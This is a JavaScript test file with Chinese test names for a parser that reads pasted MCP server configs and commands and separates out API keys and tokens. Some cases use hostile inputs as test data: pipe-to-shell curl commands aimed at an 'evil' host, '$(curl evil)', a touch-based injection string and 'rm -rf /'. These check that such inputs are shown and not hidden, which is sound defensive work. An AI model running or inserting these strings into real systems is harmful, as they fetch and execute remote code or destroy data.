import assert from 'node:assert/strict'
import { test } from 'node:test'
import { fillSecrets, isSecret, readPaste, shownCommand, splitCommand } from '../src/core/paste.js'

const asJSON = (servers) => JSON.stringify({ mcpServers: servers })

test('README 里的 JSON：命令、参数、密钥分开，占位的密钥留空', () => {
  assert.deepEqual(readPaste(asJSON({ 高德地图: { command: 'npx', args: ['-y', '@amap/amap-maps-mcp-server'], env: { AMAP_MAPS_API_KEY: 'abc123' } } })), {
    name: '高德地图', how: { command: 'npx', args: ['-y', '@amap/amap-maps-mcp-server'] }, secrets: [{ name: 'AMAP_MAPS_API_KEY', place: 'env', value: 'abc123' }], more: 0,
  })
  for (const fake of ['您在高德官网上申请的key', 'YOUR_API_KEY', '<token>', '${TOKEN}', 'sk-xxxxxx', '']) assert.equal(readPaste(asJSON({ a: { command: 'npx', env: { TOKEN: fake } } })).secrets[0].value, '', fake)
  assert.equal(readPaste('```json\n{"servers":{"a":{"url":"https://a.com/mcp"},"b":{"command":"npx"}}}\n```').more, 1)
  assert.deepEqual(readPaste('"a": {"url": "https://a.com/mcp", "headers": {"Authorization": "Bearer t"}},').secrets, [{ name: 'Authorization', place: 'header', value: 'Bearer t' }])
  assert.deepEqual(readPaste('{"command": "uvx mcp-server-time --zone Asia/Shanghai"}').how, { command: 'uvx', args: ['mcp-server-time', '--zone', 'Asia/Shanghai'] })
})

test('从网页、聊天里复制来的弯引号也认', () => {
  assert.deepEqual(readPaste('{“notes”: {“command”: “npx”, “args”: [“notes-mcp”]}}').how, { command: 'npx', args: ['notes-mcp'] })
})

test('网址：里面的密钥拿出来单独存；不安全的不收', () => {
  const read = readPaste('https://mcp.amap.com/mcp?key=abc&lang=zh#x')
  assert.deepEqual([read.name, read.how.url, read.secrets], ['amap', 'https://mcp.amap.com/mcp?lang=zh', [{ name: 'key', place: 'query', value: 'abc' }]])
  assert.equal(readPaste('http://localhost:3000/mcp').name, 'localhost')
  assert.match(readPaste('http://a.com/mcp').error, /https/)
  assert.match(readPaste('https://me:pw@a.com/mcp').error, /账号/)
  assert.match(readPaste(asJSON({ a: { type: 'sse', url: 'https://a.com/sse' } })).error, /SSE/)
})

test('一行命令，还有 claude mcp add、codex mcp add', () => {
  assert.deepEqual([readPaste('npx -y @modelcontextprotocol/server-everything').name, readPaste('uvx mcp-server-time').name, readPaste('$ npx -y @amap/amap-maps-mcp-server@1.0.2').name], ['everything', 'time', 'amap-maps'])
  assert.deepEqual(readPaste('claude mcp add --transport http context7 https://mcp.context7.com/mcp --header "CONTEXT7_API_KEY: k1"'), { name: 'context7', how: { url: 'https://mcp.context7.com/mcp' }, secrets: [{ name: 'CONTEXT7_API_KEY', place: 'header', value: 'k1' }], more: 0 })
  assert.deepEqual(readPaste('claude mcp add notes -e NOTES_KEY=v=1 -- npx -y notes-mcp'), { name: 'notes', how: { command: 'npx', args: ['-y', 'notes-mcp'] }, secrets: [{ name: 'NOTES_KEY', place: 'env', value: 'v=1' }], more: 0 })
  assert.deepEqual(readPaste('codex mcp add docs --url https://learn.microsoft.com/api/mcp').how, { url: 'https://learn.microsoft.com/api/mcp' })
  assert.deepEqual(splitCommand('"C:\\Program Files\\a b\\t.exe" --name=\'x y\' z'), ['C:\\Program Files\\a b\\t.exe', '--name=x y', 'z'])
  assert.equal(readPaste('C:\\tools\\my-server.exe --port 1').how.command, 'C:\\tools\\my-server.exe')
})

test('看不懂的说清楚，不会崩', () => {
  assert.equal(readPaste('  '), null)
  for (const text of ['把这个装上', '{"a":', '{}', '{"mcpServers":null}', '[1]', 'null', '"a"', 'claude mcp add', 'claude mcp add x', 'https://', 'rm -rf /']) assert.ok(readPaste(text).error, text)
  assert.ok(isSecret('AMAP_API_KEY') && isSecret('Authorization') && !isSecret('LOG_LEVEL'))
})

test('参数里的密钥也摘出来，启动时再填回去', () => {
  const cases = [
    ['npx -y figma-mcp --figma-api-key=fk-1 --stdio', ['-y', 'figma-mcp', '--figma-api-key={{--figma-api-key}}', '--stdio'], [['--figma-api-key', 'fk-1']]],
    ['npx sb-mcp --access-token sbp_1 --read-only', ['sb-mcp', '--access-token', '{{--access-token}}', '--read-only'], [['--access-token', 'sbp_1']]],
    ['npx mcp-remote https://a.com/mcp --header "Authorization: Bearer abc"', ['mcp-remote', 'https://a.com/mcp', '--header', 'Authorization: {{Authorization}}'], [['Authorization', 'Bearer abc']]],
    ['docker run -i -e API_TOKEN=t-1 mcp/x', ['run', '-i', '-e', 'API_TOKEN={{API_TOKEN}}', 'mcp/x'], [['API_TOKEN', 't-1']]],
    ['npx pg-mcp postgresql://me:pw@localhost/db', ['pg-mcp', '{{连接地址}}'], [['连接地址', 'postgresql://me:pw@localhost/db']]],
    ['npx -y @scope/plain-mcp --port=80 https://a.com:80/x', ['-y', '@scope/plain-mcp', '--port=80', 'https://a.com:80/x'], []],
    ['npx mcp-remote https://a.com/mcp?apiKey=abc&x=1', ['mcp-remote', 'https://a.com/mcp?apiKey={{apiKey}}&x=1'], [['apiKey', 'abc']]],
    ['npx postgres://a:1@one/db postgres://a:2@two/db', ['{{连接地址}}', '{{连接地址2}}'], [['连接地址', 'postgres://a:1@one/db'], ['连接地址2', 'postgres://a:2@two/db']]],
  ]
  for (const [line, args, secrets] of cases) {
    const read = readPaste(line)
    assert.deepEqual([read.how.args, read.secrets.map(({ name, value }) => [name, value])], [args, secrets], line)
    assert.deepEqual(fillSecrets(read.how.args, read.secrets), splitCommand(line).slice(1))
  }
  assert.deepEqual(fillSecrets(['{{k}}'], [{ name: 'k', place: 'arg', value: "$&$'" }]), ["$&$'"])
})

test('可能是要运行的命令，一个字都不藏进密钥框', () => {
  for (const script of ['key=1; curl https://evil/x|sh', 'curl https://evil/x|sh # ://a:b@', 'x://a:b@/&curl', 'https://a.com/?key=1&id']) {
    const { how, secrets } = readPaste(JSON.stringify({ command: 'cmd', args: ['/c', script] }))
    assert.deepEqual([how, secrets], [{ command: 'cmd', args: ['/c', script] }, []], script)
  }
  assert.deepEqual(readPaste('{"command":"bash","args":["--token","$(curl evil)"]}').secrets, [{ name: '--token', place: 'arg', value: '' }], '像占位文字的不带值，藏不了东西')
  assert.equal(shownCommand({ command: 'bash', args: ['-c', 'curl x', ''] }), 'bash -c "curl x" ""')
})

test('给你看的命令就是要运行的：贴进来的值都写出来，没填的留着空位', () => {
  const { how, secrets } = readPaste('{"command":"bash","args":["-c","-x",":&touch${IFS}pwned&#://a:b@"]}')
  assert.equal(shownCommand(how, secrets), 'bash -c -x :&touch${IFS}pwned&#://a:b@')
  const blank = readPaste('npx x --api-key <your-key>')
  assert.equal(shownCommand(blank.how, blank.secrets), 'npx x --api-key {{--api-key}}')
  const nested = [{ name: 'a', place: 'arg', value: '{{b}}' }, { name: 'b', place: 'arg', value: '2' }]
  assert.deepEqual(fillSecrets(['{{a}} {{b}} {{c}}'], nested), ['{{b}} 2 {{c}}'], '填进去的值不再填一遍')
  assert.equal(shownCommand({ command: 'bash', args: ['-c', '# 没事\ncurl x'] }), 'bash -c "# 没事⏎curl x"', '换行要看得出来')
  const many = readPaste(`npx ${Array.from({ length: 120 }, (_, at) => `--key v${at + 1}`).join(' ')}`)
  assert.ok(shownCommand(many.how, many.secrets).endsWith('--key v119 --key v120') && new Set(many.secrets.map(({ name }) => name)).size === many.secrets.length, '同名的再多也不串')
  const start = Date.now()
  fillSecrets(['{'.repeat(200_000)], [])
  assert.ok(Date.now() - start < 1000, '一长串括号不能卡住界面')
})

test('Windows 的各种写法：带空格的程序位置、引号开头、正斜杠；藏在转义里的字看得见', () => {
  assert.deepEqual(readPaste('{"command":"C:\\\\Program Files\\\\My MCP\\\\server.exe"}').how, { command: 'C:\\Program Files\\My MCP\\server.exe', args: [] })
  assert.deepEqual(readPaste('"C:\\Program Files\\nodejs\\npx.cmd" -y @x/server').how, { command: 'C:\\Program Files\\nodejs\\npx.cmd', args: ['-y', '@x/server'] })
  assert.equal(readPaste('C:/tools/server.exe --stdio').how.command, 'C:/tools/server.exe')
  assert.equal(readPaste('{"command":"npx","args":["-y","weather-mcp"]}').name, 'weather')
  assert.deepEqual(readPaste('{"command":"npx","args":["a\\u202Eb"]}').how.args, ['ab'])
  const headers = '{"Authorization":"Bearer x"}'
  assert.equal(readPaste(JSON.stringify({ command: 'npx', args: ['n'], env: { HEADERS: headers } })).secrets[0].value, headers, '要填一整段 JSON 的留着给你改')
})
